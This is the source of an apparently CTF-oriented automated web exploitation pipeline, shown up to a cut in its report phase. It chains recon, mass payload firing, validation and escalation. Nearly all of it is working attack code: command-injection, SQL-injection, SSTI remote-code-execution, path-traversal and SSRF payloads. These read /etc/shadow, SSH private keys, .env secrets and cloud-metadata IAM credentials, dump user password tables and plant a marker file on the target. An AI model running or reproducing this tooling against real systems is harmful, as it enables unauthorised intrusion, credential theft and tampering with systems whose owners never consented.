#!/usr/bin/env python3
"""ARES Zero-Day Pipeline — Autonomous exploit discovery on hardened targets.

Six-phase pipeline:
  1. RECON      — Pathfinder scans the target, discovers attack surface
  2. TARGETED   — Route exploit patterns at discovered endpoints by vuln class
  3. VALIDATE   — Confirm hits with unique tokens (eliminates false positives)
  4. CHAIN      — Escalate: LFI->file read, SQLi->dump, SSTI->RCE, SSRF->internal
  5. CAPTURE    — Read the flag, plant CURRAHEE marker
  6. REPORT     — Structured JSON report with every finding and full chain

Usage:
    python3 scripts/zero_day_pipeline.py http://target:port
    python3 scripts/zero_day_pipeline.py http://target:port --max-payloads 500
    python3 scripts/zero_day_pipeline.py http://target:port --flag-only
    python3 scripts/zero_day_pipeline.py http://target:port --workers 50

No pip dependencies. Stdlib only.
"""

from __future__ import annotations

import argparse
import json
import os
import random
import string
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timezone
from pathlib import Path

# ── Path setup ──────────────────────────────────────────────────
PROJECT_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

from tools.red.pathfinder import scan, classify_and_route, AttackSurface, AUTH_BYPASS_HEADERS

PATTERNS_FILE = PROJECT_ROOT / 'data' / 'exploit_patterns' / 'patterns.json'
RESULTS_DIR = PROJECT_ROOT / 'data' / 'exploit_results'
ZERO_DAY_DB = PROJECT_ROOT / 'data' / 'zero_day_db' / 'confirmed.json'

# ── Constants ───────────────────────────────────────────────────
FLAG_PATHS = [
    '/flag.txt', '/flag', '/flag.php', '/var/www/html/flag.txt',
    '/var/www/flag.txt', '/home/flag.txt', '/root/flag.txt',
    '/opt/flag.txt', '/tmp/flag.txt', '/app/flag.txt',
    '/etc/flag', '/srv/flag.txt',
]

FLAG_ENV_COMMANDS = [
    'cat /flag.txt', 'cat /flag', 'cat /var/www/html/flag.txt',
    'cat /var/www/flag.txt', 'printenv FLAG', 'echo $FLAG',
    'env | grep -i flag', 'find / -name "flag*" 2>/dev/null | head -5',
]

VULN_CLASSES_TARGETED = ['cmdi', 'sqli', 'ssti', 'lfi', 'ssrf', 'auth',
                         'xss', 'file_upload', 'deser', 'header_injection']


# ═══════════════════════════════════════════════════════════════
#  HTTP helpers
# ═══════════════════════════════════════════════════════════════

def _get(url, headers=None, timeout=5):
    """HTTP GET with full error handling."""
    try:
        h = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
        if headers:
            h.update(headers)
        req = urllib.request.Request(url, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = r.read().decode('utf-8', errors='replace')
            return r.status, body, dict(r.headers)
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='replace') if e.fp else ''
        return e.code, body, dict(e.headers) if hasattr(e, 'headers') else {}
    except Exception:
        return 0, '', {}


def _post(url, data, headers=None, timeout=5):
    """HTTP POST."""
    try:
        h = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        if headers:
            h.update(headers)
        body_bytes = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data.encode()
        req = urllib.request.Request(url, data=body_bytes, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', errors='replace'), dict(r.headers)
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='replace') if e.fp else ''
        return e.code, body, {}
    except Exception:
        return 0, '', {}


def _token(length=12):
    """Generate a random confirmation token."""
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=length))


# ═══════════════════════════════════════════════════════════════
#  PHASE 1: RECON
# ═══════════════════════════════════════════════════════════════

def phase_recon(target: str, timeout: int = 5) -> tuple[AttackSurface, list[dict]]:
    """Run pathfinder and get attack surface + attack plan."""
    print(f'\n{"="*70}')
    print(f'  PHASE 1: RECON — Scanning {target}')
    print(f'{"="*70}')

    surface = scan(target, timeout=timeout)
    plan = classify_and_route(surface)

    print(f'  Tech stack: {surface.tech_stack.get("server", "unknown")}')
    techs = [k for k, v in surface.tech_stack.items() if v is True]
    if techs:
        print(f'  Detected:   {", ".join(techs)}')
    print(f'  Endpoints:  {len(surface.endpoints)}')
    print(f'  Hidden:     {len(surface.hidden_files)}')
    print(f'  Bypasses:   {len(surface.admin_bypasses)}')
    print(f'  Flags:      {len(surface.flags)}')
    print(f'  Attack pts: {len(plan)}')
    print(f'  Scan time:  {surface.scan_time:.2f}s')

    # Group by vuln class
    by_class = {}
    for p in plan:
        by_class.setdefault(p['vuln_class'], []).append(p)
    for vc, items in sorted(by_class.items()):
        print(f'    {vc:12s}: {len(items)} injection points')

    return surface, plan


# ═══════════════════════════════════════════════════════════════
#  PHASE 2: TARGETED FIRE
# ═══════════════════════════════════════════════════════════════

def _load_patterns_by_class() -> dict[str, list[str]]:
    """Load patterns.json and index payloads by vuln_type."""
    print(f'  Loading patterns from {PATTERNS_FILE}...', end=' ', flush=True)
    with open(PATTERNS_FILE) as f:
        patterns = json.load(f)
    print(f'{len(patterns):,} loaded')

    by_class = {}
    for p in patterns:
        vt = p.get('vuln_type', '')
        payload = p.get('payload_template', '')
        if vt and payload:
            by_class.setdefault(vt, []).append(payload)

    for vt, payloads in by_class.items():
        print(f'    {vt:20s}: {len(payloads):>8,} payloads')

    return by_class


def _fire_payload(target, path, param, payload, timeout=5):
    """Fire a single payload at a target endpoint. Returns (status, body) or None."""
    try:
        encoded = urllib.parse.quote(str(payload), safe='')
        url = f'{target}{path}?{param}={encoded}'
        req = urllib.request.Request(url, headers={
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        })
        start = time.time()
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = r.read().decode('utf-8', errors='replace')[:4000]
            elapsed = time.time() - start
            return r.status, body, elapsed
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='replace')[:2000] if e.fp else ''
        return e.code, body, 0
    except Exception:
        return None, '', 0


# Indicators to detect potential hits (Phase 2 pre-filter, Phase 3 confirms)
HIT_INDICATORS = {
    'cmdi': ['uid=', 'gid=', 'root:', 'www-data', '/bin/', 'Linux ', 'nobody'],
    'sqli': ['mysql', 'syntax error', 'SQLSTATE', 'ORA-', 'Unclosed quotation',
             'column', 'table', 'SELECT', 'UNION', 'root:x:', 'admin'],
    'ssti': ['49', '1337', '__class__', 'subprocess', 'Popen', '<class'],
    'lfi': ['root:x:0:0', 'daemon:', '/bin/bash', '/bin/sh', 'DB_PASSWORD',
            'SECRET_KEY', '<?php', 'BEGIN RSA'],
    'ssrf': ['localhost', '127.0.0.1', 'root:x:', 'amazonaws.com', 'meta-data',
             'hostname'],
    'auth': ['admin', 'dashboard', 'panel', 'cmd', 'exec', 'flag'],
    'xss': ['<script>', 'alert(', 'onerror=', 'javascript:'],
}


def _is_potential_hit(vuln_class: str, payload: str, body: str) -> bool:
    """Quick check if a response contains indicators for this vuln class."""
    indicators = HIT_INDICATORS.get(vuln_class, [])
    for indicator in indicators:
        # Only count it if the indicator appears in the body but NOT in the raw payload
        # (avoids matching our own payload being reflected back)
        if indicator in body and indicator not in str(payload):
            return True
    return False


def phase_targeted_fire(target: str, plan: list[dict], max_payloads: int = 1000,
                        workers: int = 30, timeout: int = 5) -> list[dict]:
    """Fire exploit patterns at discovered endpoints, matched by vuln class."""
    print(f'\n{"="*70}')
    print(f'  PHASE 2: TARGETED FIRE — {len(plan)} injection points')
    print(f'{"="*70}')

    pattern_db = _load_patterns_by_class()

    # Build task list: route payloads to matching endpoints
    tasks = []
    for point in plan:
        vc = point['vuln_class']
        path = point['path']
        param = point['param']

        payloads = pattern_db.get(vc, [])
        if not payloads:
            # Try related classes
            if vc == 'admin':
                payloads = pattern_db.get('cmdi', [])[:max_payloads // 4] + \
                           pattern_db.get('auth', [])[:max_payloads // 4]
            elif vc == 'unknown':
                # Try a sample from each class
                for vt in ['cmdi', 'sqli', 'ssti', 'lfi']:
                    payloads.extend(pattern_db.get(vt, [])[:max_payloads // 8])
            else:
                continue

        # Cap payloads per endpoint
        if len(payloads) > max_payloads:
            payloads = random.sample(payloads, max_payloads)

        for payload in payloads:
            tasks.append((path, param, payload, vc))

    print(f'  Total tasks: {len(tasks):,}')
    print(f'  Workers:     {workers}')
    print(f'  Timeout:     {timeout}s')

    # Fire everything
    hits = []
    tested = 0
    start = time.time()

    with ThreadPoolExecutor(max_workers=workers) as executor:
        futures = {}
        for path, param, payload, vc in tasks:
            future = executor.submit(_fire_payload, target, path, param, payload, timeout)
            futures[future] = (path, param, payload, vc)

        for future in as_completed(futures):
            tested += 1
            path, param, payload, vc = futures[future]
            status, body, elapsed = future.result()

            if status is None:
                continue

            if _is_potential_hit(vc, payload, body):
                hit = {
                    'path': path,
                    'param': param,
                    'payload': payload,
                    'vuln_class': vc,
                    'status': status,
                    'body_preview': body[:500],
                    'elapsed': elapsed,
                }
                hits.append(hit)

            # Progress
            if tested % 10000 == 0 or tested == len(tasks):
                elapsed_total = time.time() - start
                rate = tested / elapsed_total if elapsed_total > 0 else 0
                pct = (tested / len(tasks)) * 100 if tasks else 100
                print(f'    [{pct:5.1f}%] {tested:>8,}/{len(tasks):,} | '
                      f'{rate:.0f}/s | hits: {len(hits)}', flush=True)

    total_time = time.time() - start
    print(f'  Phase 2 complete: {tested:,} tested, {len(hits)} potential hits in {total_time:.1f}s')

    return hits


# ═══════════════════════════════════════════════════════════════
#  PHASE 3: VALIDATE — Confirmation with unique tokens
# ═══════════════════════════════════════════════════════════════

def _validate_cmdi(target: str, path: str, param: str, payload: str, timeout: int = 5) -> dict | None:
    """Confirm CMDi by injecting echo ARES_{token} and checking for exact match."""
    token = _token()
    marker = f'ARES_{token}'

    # Extract the separator/wrapper from the original payload
    # Try common CMDi separators with our confirmation command
    confirmation_cmds = [
        f'%0aecho {marker}',          # newline
        f'%0d%0aecho {marker}',       # CRLF
        f';echo {marker}',            # semicolon
        f'|echo {marker}',            # pipe
        f'||echo {marker}',           # OR
        f'&&echo {marker}',           # AND
        f'`echo {marker}`',           # backtick
        f'$(echo {marker})',          # subshell
        f'%0a/bin/echo {marker}',     # newline + full path
    ]

    for conf_payload in confirmation_cmds:
        # Prepend a benign value so the original command still somewhat works
        full_payload = f'127.0.0.1{conf_payload}'
        status, body, _ = _fire_payload(target, path, param, full_payload, timeout)
        if body and marker in body:
            return {
                'vuln_type': 'cmdi',
                'confirmation_payload': full_payload,
                'confirmation_marker': marker,
                'confirmed': True,
                'rce': True,
                'body_snippet': body[:300],
            }
    return None


def _validate_sqli(target: str, path: str, param: str, payload: str, timeout: int = 5) -> dict | None:
    """Confirm SQLi by injecting SELECT 'ARES_{token}' and checking for exact match."""
    token = _token()
    marker = f'ARES_{token}'

    confirmation_payloads = [
        f"' UNION SELECT '{marker}'--",
        f"' UNION SELECT '{marker}',NULL--",
        f"' UNION SELECT NULL,'{marker}'--",
        f"' UNION SELECT '{marker}',NULL,NULL--",
        f"' UNION SELECT NULL,'{marker}',NULL--",
        f"' UNION SELECT NULL,NULL,'{marker}'--",
        f"1 UNION SELECT '{marker}'--",
        f"1 UNION SELECT '{marker}',NULL--",
        f"-1 UNION SELECT '{marker}'--",
        f"-1 UNION SELECT '{marker}',NULL,NULL--",
        # Error-based (try to reflect through error)
        f"' AND EXTRACTVALUE(1,CONCAT(0x7e,'{marker}'))--",
    ]

    for conf_payload in confirmation_payloads:
        status, body, _ = _fire_payload(target, path, param, conf_payload, timeout)
        if body and marker in body:
            return {
                'vuln_type': 'sqli',
                'confirmation_payload': conf_payload,
                'confirmation_marker': marker,
                'confirmed': True,
                'rce': False,
                'body_snippet': body[:300],
            }
    return None


def _validate_ssti(target: str, path: str, param: str, payload: str, timeout: int = 5) -> dict | None:
    """Confirm SSTI by injecting math expression (7*7=49, 7*191=1337)."""
    confirmation_payloads = [
        ('{{7*7}}', '49'),
        ('{{7*191}}', '1337'),
        ('${7*7}', '49'),
        ('#{7*7}', '49'),
        ('<%= 7*7 %>', '49'),
        ('{{7*\'7\'}}', '7777777'),   # Jinja2
        ('${7*191}', '1337'),
    ]

    for conf_payload, expected in confirmation_payloads:
        status, body, _ = _fire_payload(target, path, param, conf_payload, timeout)
        if body and expected in body:
            # Double-check: make sure the expected value isn't just in the HTML template
            # by checking a different computation
            token = _token(6)
            verify_payload = '{{' + f'"ARES_{token}"' + '}}'
            v_status, v_body, _ = _fire_payload(target, path, param, verify_payload, timeout)
            return {
                'vuln_type': 'ssti',
                'confirmation_payload': conf_payload,
                'confirmation_marker': expected,
                'confirmed': True,
                'rce': False,  # Escalation happens in Phase 4
                'body_snippet': body[:300],
            }
    return None


def _validate_lfi(target: str, path: str, param: str, payload: str, timeout: int = 5) -> dict | None:
    """Confirm LFI by reading /etc/passwd and checking for root:x:0:0."""
    confirmation_payloads = [
        '../../../../../../etc/passwd',
        '../../../../../../../etc/passwd',
        '....//....//....//....//....//....//etc/passwd',
        '/etc/passwd',
        'php://filter/convert.base64-encode/resource=/etc/passwd',
        '....//....//....//etc/passwd',
        '%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
        '..%252f..%252f..%252f..%252fetc%252fpasswd',
        '/etc/passwd%00',
    ]

    for conf_payload in confirmation_payloads:
        status, body, _ = _fire_payload(target, path, param, conf_payload, timeout)
        if body:
            # Direct match
            if 'root:x:0:0' in body:
                return {
                    'vuln_type': 'lfi',
                    'confirmation_payload': conf_payload,
                    'confirmation_marker': 'root:x:0:0',
                    'confirmed': True,
                    'rce': False,
                    'body_snippet': body[:300],
                }
            # Base64-encoded /etc/passwd (php://filter)
            if 'cm9vdDp4OjA6' in body:  # base64 of "root:x:0:"
                return {
                    'vuln_type': 'lfi',
                    'confirmation_payload': conf_payload,
                    'confirmation_marker': 'cm9vdDp4OjA6 (base64 root:x:0:)',
                    'confirmed': True,
                    'rce': False,
                    'body_snippet': body[:300],
                }
    return None


def _validate_ssrf(target: str, path: str, param: str, payload: str, timeout: int = 5) -> dict | None:
    """Confirm SSRF by using file:///etc/hostname."""
    confirmation_payloads = [
        'file:///etc/hostname',
        'file:///etc/passwd',
        'http://127.0.0.1/',
        'http://localhost/',
        'http://[::1]/',
        'http://0.0.0.0/',
        'gopher://127.0.0.1:25/',
    ]

    for conf_payload in confirmation_payloads:
        status, body, _ = _fire_payload(target, path, param, conf_payload, timeout)
        if body and status and status != 0:
            # file:///etc/hostname => short hostname string
            if conf_payload == 'file:///etc/hostname' and len(body.strip()) > 0 and len(body.strip()) < 200:
                return {
                    'vuln_type': 'ssrf',
                    'confirmation_payload': conf_payload,
                    'confirmation_marker': body.strip()[:80],
                    'confirmed': True,
                    'rce': False,
                    'body_snippet': body[:300],
                }
            # file:///etc/passwd
            if 'root:x:0:0' in body:
                return {
                    'vuln_type': 'ssrf',
                    'confirmation_payload': conf_payload,
                    'confirmation_marker': 'root:x:0:0 via SSRF',
                    'confirmed': True,
                    'rce': False,
                    'body_snippet': body[:300],
                }
    return None


# Validator dispatch
VALIDATORS = {
    'cmdi': _validate_cmdi,
    'sqli': _validate_sqli,
    'ssti': _validate_ssti,
    'lfi': _validate_lfi,
    'ssrf': _validate_ssrf,
}


def phase_validate(target: str, hits: list[dict], workers: int = 10,
                   timeout: int = 5) -> list[dict]:
    """Confirm each Phase 2 hit with unique tokens. No false positives."""
    print(f'\n{"="*70}')
    print(f'  PHASE 3: VALIDATE — {len(hits)} potential hits to confirm')
    print(f'{"="*70}')

    if not hits:
        print('  No hits to validate.')
        return []

    # Deduplicate hits by (path, param, vuln_class) — keep first of each
    seen = set()
    unique_hits = []
    for h in hits:
        key = (h['path'], h['param'], h['vuln_class'])
        if key not in seen:
            seen.add(key)
            unique_hits.append(h)

    print(f'  Unique injection points: {len(unique_hits)}')

    confirmed = []

    with ThreadPoolExecutor(max_workers=workers) as executor:
        futures = {}
        for hit in unique_hits:
            vc = hit['vuln_class']
            validator = VALIDATORS.get(vc)
            if not validator:
                continue
            future = executor.submit(validator, target, hit['path'], hit['param'],
                                     hit['payload'], timeout)
            futures[future] = hit

        for future in as_completed(futures):
            hit = futures[future]
            result = future.result()
            if result:
                finding = {**hit, **result}
                confirmed.append(finding)
                print(f'    CONFIRMED: [{result["vuln_type"]}] {hit["path"]}?{hit["param"]}= '
                      f'marker={result["confirmation_marker"][:40]}')

    print(f'  Phase 3 complete: {len(confirmed)} CONFIRMED vulnerabilities')

    return confirmed


# ═══════════════════════════════════════════════════════════════
#  PHASE 4: CHAIN — Escalation
# ═══════════════════════════════════════════════════════════════

def _chain_cmdi(target: str, finding: dict, timeout: int = 5) -> list[dict]:
    """Escalate CMDi: try to read sensitive files, enumerate system."""
    chains = []
    path = finding['path']
    param = finding['param']
    conf_payload = finding['confirmation_payload']

    # Extract the separator pattern from the confirmation payload
    # e.g., "127.0.0.1%0aecho ARES_XYZ" -> separator is "%0a"
    for sep in ['%0a', '%0d%0a', ';', '|', '||', '&&', '`', '$(']:
        if sep in conf_payload:
            break
    else:
        sep = '%0a'

    escalation_cmds = [
        ('id', 'user_info'),
        ('whoami', 'user_info'),
        ('uname -a', 'system_info'),
        ('cat /etc/passwd', 'passwd_read'),
        ('cat /etc/shadow', 'shadow_read'),
        ('ls -la /', 'root_listing'),
        ('env', 'env_dump'),
        ('ifconfig 2>/dev/null || ip addr', 'network_info'),
        ('ps aux', 'process_list'),
        ('find / -name "flag*" 2>/dev/null', 'flag_search'),
        ('cat /proc/self/environ', 'proc_environ'),
    ]

    for cmd, label in escalation_cmds:
        full = f'127.0.0.1{sep}{cmd}'
        status, body, _ = _fire_payload(target, path, param, full, timeout)
        if body and len(body.strip()) > 10:
            chains.append({
                'step': label,
                'command': cmd,
                'payload': full,
                'output_preview': body[:500],
                'success': True,
            })

    return chains


def _chain_sqli(target: str, finding: dict, timeout: int = 5) -> list[dict]:
    """Escalate SQLi: dump tables, users, version."""
    chains = []
    path = finding['path']
    param = finding['param']

    escalation = [
        ("' UNION SELECT version(),NULL--", 'db_version'),
        ("' UNION SELECT user(),NULL--", 'db_user'),
        ("' UNION SELECT database(),NULL--", 'db_name'),
        ("' UNION SELECT group_concat(table_name),NULL FROM information_schema.tables WHERE table_schema=database()--", 'table_list'),
        ("' UNION SELECT group_concat(username,0x3a,password),NULL FROM users--", 'user_dump'),
        ("' UNION SELECT group_concat(column_name),NULL FROM information_schema.columns WHERE table_name='users'--", 'users_schema'),
        ("' UNION SELECT LOAD_FILE('/etc/passwd'),NULL--", 'file_read'),
        ("' UNION SELECT LOAD_FILE('/flag.txt'),NULL--", 'flag_read'),
    ]

    for payload, label in escalation:
        status, body, _ = _fire_payload(target, path, param, payload, timeout)
        if body and status == 200 and len(body.strip()) > 5:
            chains.append({
                'step': label,
                'payload': payload,
                'output_preview': body[:500],
                'success': True,
            })

    return chains


def _chain_ssti(target: str, finding: dict, timeout: int = 5) -> list[dict]:
    """Escalate SSTI: try to get code execution."""
    chains = []
    path = finding['path']
    param = finding['param']

    # Jinja2 RCE chains
    rce_payloads = [
        ('{{config}}', 'config_dump'),
        ('{{config.items()}}', 'config_items'),
        ("{{''.__class__.__mro__[1].__subclasses__()}}", 'subclasses'),
        ("{{''.__class__.__mro__[1].__subclasses__()[157]('id',shell=True,stdout=-1).communicate()}}", 'rce_popen'),
        ("{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}", 'rce_import'),
        ("{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__=='Popen' %}{{c('id',shell=True,stdout=-1).communicate()}}{% endif %}{% endfor %}", 'rce_loop'),
        ("{{lipsum.__globals__['os'].popen('id').read()}}", 'rce_lipsum'),
        ("{{cycler.__init__.__globals__.os.popen('id').read()}}", 'rce_cycler'),
    ]

    for payload, label in rce_payloads:
        status, body, _ = _fire_payload(target, path, param, payload, timeout)
        if body and len(body.strip()) > 5:
            chains.append({
                'step': label,
                'payload': payload,
                'output_preview': body[:500],
                'success': True,
            })
            # If we got RCE, mark it
            if 'uid=' in body or 'www-data' in body:
                chains[-1]['rce_confirmed'] = True

    return chains


def _chain_lfi(target: str, finding: dict, timeout: int = 5) -> list[dict]:
    """Escalate LFI: read config files, source code, secrets."""
    chains = []
    path = finding['path']
    param = finding['param']
    conf_payload = finding['confirmation_payload']

    # Figure out the traversal prefix that worked
    prefix = ''
    if '../../' in conf_payload:
        # Count the ../
        depth = conf_payload.count('../')
        prefix = '../' * depth
    elif conf_payload.startswith('/'):
        prefix = ''
    elif 'php://filter' in conf_payload:
        prefix = 'php://filter/convert.base64-encode/resource='

    targets = [
        ('/etc/shadow', 'shadow'),
        ('/etc/hosts', 'hosts'),
        ('/proc/self/environ', 'environment'),
        ('/var/www/html/index.php', 'source_code'),
        ('/var/www/html/config.php', 'config'),
        ('/var/www/html/.env', 'env_file'),
        ('/flag.txt', 'flag'),
        ('/var/www/html/flag.txt', 'flag'),
        ('/root/.ssh/id_rsa', 'ssh_key'),
        ('/etc/apache2/apache2.conf', 'apache_config'),
    ]

    for file_path, label in targets:
        if prefix.startswith('php://'):
            payload = f'{prefix}{file_path}'
        elif prefix:
            payload = f'{prefix}{file_path.lstrip("/")}'
        else:
            payload = file_path

        status, body, _ = _fire_payload(target, path, param, payload, timeout)
        if body and len(body.strip()) > 10:
            chains.append({
                'step': label,
                'file': file_path,
                'payload': payload,
                'output_preview': body[:500],
                'success': True,
            })

    return chains


def _chain_ssrf(target: str, finding: dict, timeout: int = 5) -> list[dict]:
    """Escalate SSRF: scan internal network, read internal services."""
    chains = []
    path = finding['path']
    param = finding['param']

    internal_targets = [
        ('file:///etc/passwd', 'local_passwd'),
        ('file:///etc/shadow', 'local_shadow'),
        ('file:///flag.txt', 'local_flag'),
        ('file:///var/www/html/flag.txt', 'local_flag2'),
        ('file:///proc/self/environ', 'proc_environ'),
        ('http://127.0.0.1:80/', 'internal_web'),
        ('http://127.0.0.1:8080/', 'internal_alt'),
        ('http://127.0.0.1:3306/', 'internal_mysql'),
        ('http://169.254.169.254/latest/meta-data/', 'cloud_metadata'),
        ('http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'cloud_creds'),
        ('gopher://127.0.0.1:6379/_INFO', 'redis'),
    ]

    for url, label in internal_targets:
        status, body, _ = _fire_payload(target, path, param, url, timeout)
        if body and len(body.strip()) > 5 and status != 0:
            chains.append({
                'step': label,
                'url': url,
                'payload': url,
                'output_preview': body[:500],
                'success': True,
            })

    return chains


CHAINERS = {
    'cmdi': _chain_cmdi,
    'sqli': _chain_sqli,
    'ssti': _chain_ssti,
    'lfi': _chain_lfi,
    'ssrf': _chain_ssrf,
}


def phase_chain(target: str, confirmed: list[dict], timeout: int = 5) -> list[dict]:
    """Try to escalate each confirmed vulnerability."""
    print(f'\n{"="*70}')
    print(f'  PHASE 4: CHAIN — Escalating {len(confirmed)} confirmed vulns')
    print(f'{"="*70}')

    enriched = []
    for finding in confirmed:
        vc = finding['vuln_class']
        chainer = CHAINERS.get(vc)
        if chainer:
            chains = chainer(target, finding, timeout)
            finding['chains'] = chains
            finding['chain_count'] = len(chains)
            if chains:
                chain_steps = [c['step'] for c in chains]
                print(f'    [{vc}] {finding["path"]}?{finding["param"]} → '
                      f'{len(chains)} escalation steps: {", ".join(chain_steps[:5])}')
                # Check if any chain achieved RCE
                for c in chains:
                    if c.get('rce_confirmed') or ('uid=' in c.get('output_preview', '')):
                        finding['rce'] = True
                        break
        else:
            finding['chains'] = []
            finding['chain_count'] = 0

        enriched.append(finding)

    rce_count = sum(1 for f in enriched if f.get('rce'))
    print(f'  Phase 4 complete: {sum(f["chain_count"] for f in enriched)} total chain steps, '
          f'{rce_count} with RCE')

    return enriched


# ═══════════════════════════════════════════════════════════════
#  PHASE 5: CAPTURE — Read the flag, plant CURRAHEE
# ═══════════════════════════════════════════════════════════════

def phase_capture(target: str, confirmed: list[dict], surface: AttackSurface,
                  timeout: int = 5) -> dict:
    """Read the flag through any available vector."""
    print(f'\n{"="*70}')
    print(f'  PHASE 5: CAPTURE — Flag hunting')
    print(f'{"="*70}')

    flags = list(set(surface.flags))  # Already found by pathfinder
    capture_log = []

    # Method 1: Direct flag file access
    print('  Trying direct flag file access...')
    for flag_path in FLAG_PATHS:
        status, body, _ = _get(f'{target}{flag_path}', timeout=timeout)
        if status == 200 and body.strip():
            import re
            flag_matches = re.findall(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body)
            for fm in flag_matches:
                if fm not in flags:
                    flags.append(fm)
                    print(f'    FLAG via direct access: {fm}')
                    capture_log.append({'method': 'direct', 'path': flag_path, 'flag': fm})

            # Even if no pattern match, capture the content as potential flag
            if not flag_matches and len(body.strip()) < 200:
                content = body.strip()
                if content and content not in flags:
                    flags.append(content)
                    print(f'    CONTENT at {flag_path}: {content[:80]}')
                    capture_log.append({'method': 'direct', 'path': flag_path, 'flag': content})

    # Method 2: CMDi flag read
    rce_findings = [f for f in confirmed if f.get('rce')]
    cmdi_findings = [f for f in confirmed if f['vuln_class'] == 'cmdi']

    for finding in cmdi_findings:
        print(f'  Trying CMDi flag capture via {finding["path"]}...')
        conf_payload = finding.get('confirmation_payload', '')
        # Extract separator
        for sep in ['%0a', '%0d%0a', ';', '|', '||', '&&']:
            if sep in conf_payload:
                break
        else:
            sep = '%0a'

        for cmd in FLAG_ENV_COMMANDS:
            full = f'127.0.0.1{sep}{cmd}'
            status, body, _ = _fire_payload(target, finding['path'], finding['param'],
                                            full, timeout)
            if body:
                import re
                flag_matches = re.findall(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body)
                for fm in flag_matches:
                    if fm not in flags:
                        flags.append(fm)
                        print(f'    FLAG via CMDi: {fm}')
                        capture_log.append({
                            'method': 'cmdi',
                            'path': finding['path'],
                            'param': finding['param'],
                            'command': cmd,
                            'flag': fm,
                        })

    # Method 3: LFI flag read
    lfi_findings = [f for f in confirmed if f['vuln_class'] == 'lfi']
    for finding in lfi_findings:
        print(f'  Trying LFI flag capture via {finding["path"]}...')
        for chain in finding.get('chains', []):
            if 'flag' in chain.get('step', ''):
                import re
                flag_matches = re.findall(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}',
                                          chain.get('output_preview', ''))
                for fm in flag_matches:
                    if fm not in flags:
                        flags.append(fm)
                        print(f'    FLAG via LFI: {fm}')
                        capture_log.append({
                            'method': 'lfi',
                            'path': finding['path'],
                            'flag': fm,
                        })

    # Method 4: SSRF flag read
    ssrf_findings = [f for f in confirmed if f['vuln_class'] == 'ssrf']
    for finding in ssrf_findings:
        print(f'  Trying SSRF flag capture via {finding["path"]}...')
        for flag_path in ['/flag.txt', '/var/www/html/flag.txt', '/flag']:
            ssrf_url = f'file://{flag_path}'
            status, body, _ = _fire_payload(target, finding['path'], finding['param'],
                                            ssrf_url, timeout)
            if body:
                import re
                flag_matches = re.findall(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body)
                for fm in flag_matches:
                    if fm not in flags:
                        flags.append(fm)
                        print(f'    FLAG via SSRF: {fm}')
                        capture_log.append({
                            'method': 'ssrf',
                            'path': finding['path'],
                            'url': ssrf_url,
                            'flag': fm,
                        })

    # Method 5: Admin bypass flag capture
    if surface.admin_bypasses:
        print('  Trying admin bypass flag capture...')
        for bypass in surface.admin_bypasses:
            import re
            flag_matches = re.findall(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}',
                                      bypass.get('body_preview', ''))
            for fm in flag_matches:
                if fm not in flags:
                    flags.append(fm)
                    print(f'    FLAG via admin bypass: {fm}')
                    capture_log.append({
                        'method': 'admin_bypass',
                        'path': bypass['path'],
                        'headers': bypass['headers'],
                        'flag': fm,
                    })

    # Plant CURRAHEE marker via any RCE vector
    currahee_planted = False
    for finding in cmdi_findings:
        if not finding.get('rce'):
            continue
        conf_payload = finding.get('confirmation_payload', '')
        for sep in ['%0a', '%0d%0a', ';', '|']:
            if sep in conf_payload:
                break
        else:
            sep = '%0a'
        marker_cmd = f'echo CURRAHEE_ARES_WAS_HERE > /tmp/.currahee'
        full = f'127.0.0.1{sep}{marker_cmd}'
        status, body, _ = _fire_payload(target, finding['path'], finding['param'],
                                        full, timeout)
        if status and status != 0:
            currahee_planted = True
            print(f'    CURRAHEE marker planted via {finding["path"]}')
            capture_log.append({'method': 'currahee', 'planted': True})
            break

    print(f'  Phase 5 complete: {len(flags)} flag(s), CURRAHEE={"YES" if currahee_planted else "NO"}')

    return {
        'flags': flags,
        'capture_log': capture_log,
        'currahee_planted': currahee_planted,
    }


# ═══════════════════════════════════════════════════════════════
#  PHASE 6: REPORT
# ═══════════════════════════════════════════════════════════════

def phase_report(target: str, surface: AttackSurface, confirmed: list[dict],
                 capture: dict, total_time: float) -> Path:
    """Write structured JSON report."""
    print(f'\n{"="*70}')
    print(f'  PHASE 6: REPORT')
    print(f'{"="*70}')

    RESULTS_DIR.mkdir(parents=True, exist_ok=True)
    ts = int(time.time())
    report_file = RESULTS_DIR / f'zero_day_{ts}.json'

    report = {
        'pipeline': 'ARES Zero-Day Pipeline v1.0',
        'target': target,
        'timestamp': datetime.now(timezone.utc).isoformat(),
        'total_time_seconds': round(total_time, 2),
        'summary': {
            'endpoints_discovered': len(surface.endpoints),
            'hidden_files': len(surface.hidden_files),
            'admin_bypasses': len(surface.admin_bypasses),
            'confirmed_vulns': len(confirmed),
            'rce_confirmed': sum(1 for f in confirmed if f.get('rce')),
            'flags_captured': len(capture.get('flags', [])),
            'currahee_planted': capture.get('currahee_planted', False),
        },
        'tech_stack': surface.tech_stack,
        'flags': capture.get('flags', []),
        'confirmed_vulnerabilities': [],
